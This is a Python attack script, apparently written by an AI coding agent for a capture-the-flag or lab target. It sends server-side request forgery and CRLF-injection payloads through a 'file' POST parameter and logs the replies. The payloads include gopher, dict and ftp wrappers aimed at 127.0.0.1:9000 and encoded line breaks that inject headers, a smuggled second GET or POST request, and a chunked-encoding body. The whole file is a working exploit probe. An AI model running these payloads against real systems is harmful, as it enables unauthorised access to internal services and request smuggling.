#!/usr/bin/env python3
from __future__ import annotations

import json
import re
import sys
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
URL = sys.argv[1] if len(sys.argv) > 1 else (ROOT / "target_url.txt").read_text().strip()
OUT = ROOT / "url_crlf_wrappers.out"


def hit(path: str) -> dict:
    data = urllib.parse.urlencode({"submit": "{}", "key": "x", "file": path}).encode()
    req = urllib.request.Request(URL, data=data, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=12) as r:
            text = r.read().decode("utf-8", "replace")
            status = r.status
    except Exception as exc:
        return {"path": path, "error": exc.__class__.__name__, "message": str(exc)}
    m = re.search(r'<div id="result">(.*)</div>', text, re.S)
    result = m.group(1) if m else text[:300]
    return {"path": path, "status": status, "result": result, "prefix": text[:500].replace("\n", "\\n")}


def main() -> None:
    paths = [
        "gopher://127.0.0.1:9000/_AAAA",
        "dict://127.0.0.1:9000/AAAA",
        "ftp://127.0.0.1:9000/AAAA",
        "http://127.0.0.1/%0d%0aX-Codex:%20crlf",
        "http://127.0.0.1/%0d%0a%0d%0aGET%20/index.php%20HTTP/1.1%0d%0aHost:%20127.0.0.1%0d%0a%0d%0a",
        "http://127.0.0.1:80/%0d%0a%0d%0aPOST%20/index.php%20HTTP/1.1%0d%0aHost:%20127.0.0.1%0d%0aContent-Length:%2020%0d%0a%0d%0asubmit={}&key=x&file=data:,abc",
        "http://localhost/%0d%0aTransfer-Encoding:%20chunked%0d%0a%0d%0a0%0d%0a%0d%0a",
    ]
    lines = [json.dumps({"url": URL}, sort_keys=True)]
    for p in paths:
        lines.append(json.dumps(hit(p), sort_keys=True))
    OUT.write_text("\n".join(lines) + "\n")
    print(OUT)


if __name__ == "__main__":
    main()
